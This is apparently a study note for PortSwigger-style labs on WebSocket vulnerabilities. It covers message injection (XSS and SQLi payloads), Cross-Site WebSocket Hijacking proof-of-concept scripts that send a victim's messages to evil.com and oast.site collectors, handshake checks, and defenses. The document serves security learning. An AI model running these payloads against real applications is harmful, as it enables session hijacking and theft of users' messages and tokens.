# 🧦 WebSocket Vulnerabilities
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** The app uses WebSockets (`ws://`/`wss://`) and the usual web bugs apply to messages, or the handshake lacks origin/CSRF protection.
>
> **FLOW:** INTERCEPT HANDSHAKE + MESSAGES → INJECT INTO MESSAGES (XSS/SQLi) → TEST CSWSH ON HANDSHAKE
>
> **PRIMARY CHECKS:** tamper WS messages in Burp · handshake `Origin` not validated → CSWSH
>
> **GOAL:** XSS/SQLi via messages, or hijack the socket cross-site (CSWSH) to act as/read the victim.

---

## 🎯 OBJECTIVE

WebSockets are just a long-lived bidirectional channel — so **any** input in a message can carry the classic injections, and the HTTP **handshake** can suffer CSRF (Cross-Site WebSocket Hijacking) if it only authenticates via cookies and doesn't check `Origin`.

---

# 🔎 01 — RECON

> [!CHECK]
> In Burp, use the **WebSockets history** tab. Inspect:
> - the handshake (`GET ... Upgrade: websocket`, `Sec-WebSocket-Key`, `Origin`)
> - message format (JSON? plain?) — every field is an injection candidate
> - whether the handshake is authenticated **only** by cookies (→ CSWSH risk)

---

# 💥 02 — EXPLOITATION

## Injection via messages
```json
// Reflected into other users' chat → stored XSS
{"message":"<img src=x onerror=alert(document.cookie)>"}
// SQLi / command injection if the message hits a backend query
{"user":"' OR 1=1-- -"}
```

## Cross-Site WebSocket Hijacking (CSWSH)
> [!WHEN]
> Handshake relies on cookies and doesn't validate `Origin`. From your page, open a socket to the target — the victim's cookies ride along — then read/send messages as them.
```html
<script>
var ws = new WebSocket('wss://target/chat');
ws.onopen = () => ws.send('READY');
ws.onmessage = e => fetch('https://evil.com/?d='+encodeURIComponent(e.data));
</script>
```
Deliver to a logged-in victim → you receive their WebSocket messages (chat history, tokens) and can send messages as them.

## Manipulating the handshake
```text
- Spoofable X-Forwarded-For in handshake → IP-based trust bypass
- Missing Origin check → CSWSH
- Secrets/user id in handshake params → tamper
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> A crafted message executes JS for another user (XSS) or returns DB output (SQLi); or your off-site page opens the socket with the victim's session and exfiltrates their messages (CSWSH confirmed).

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Validate `Origin` on handshake | Stops CSWSH |
| CSRF token on handshake | Don't authenticate by cookie alone |
| Treat messages as untrusted input | Encode on output, parameterize queries |
| Use `wss://` (TLS) | Prevents MITM/tampering in transit |

---

# ⚡ 05 — QUICK REFERENCE

| Test | How |
|---|---|
| Message XSS | inject `<img onerror>` into a field |
| Message SQLi | `' OR 1=1-- -` in a field |
| CSWSH | off-site `new WebSocket()` with victim cookies |
| Handshake | check `Origin` validation + CSRF token |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **Two angles: the messages and the handshake.** Messages are just input — all the injection classes apply, and reflected ones become *stored* when broadcast to other users. The handshake is an HTTP request — if it's cookie-authenticated with no `Origin`/CSRF check, you get **CSWSH**: open the socket from your site and act as the victim. Burp's WebSockets history is where you live for this.

---

# 🧰 OPERATOR ARSENAL

### CSWSH PoC (deliver to logged-in victim)
```html
<script>
var ws=new WebSocket('wss://target/chat');
ws.onopen=()=>ws.send('READY');
ws.onmessage=e=>fetch('https://oast.site/?d='+encodeURIComponent(e.data));
</script>
```
### Message injection (Burp → WebSockets history → edit & resend)
```json
{"message":"<img src=x onerror=alert(document.cookie)>"}
{"user":"' OR 1=1-- -"}
```
### Handshake checks
```text
- Does the handshake validate Origin? (no → CSWSH)
- Is there a CSRF token on the Upgrade request?
- Spoofable X-Forwarded-For for IP trust?
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Inspected handshake + message format in Burp
> - [ ] Injected into every message field (XSS/SQLi) — reflected becomes stored
> - [ ] Tested CSWSH (off-site socket with victim cookies)
> - [ ] Checked Origin validation + CSRF token on handshake

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
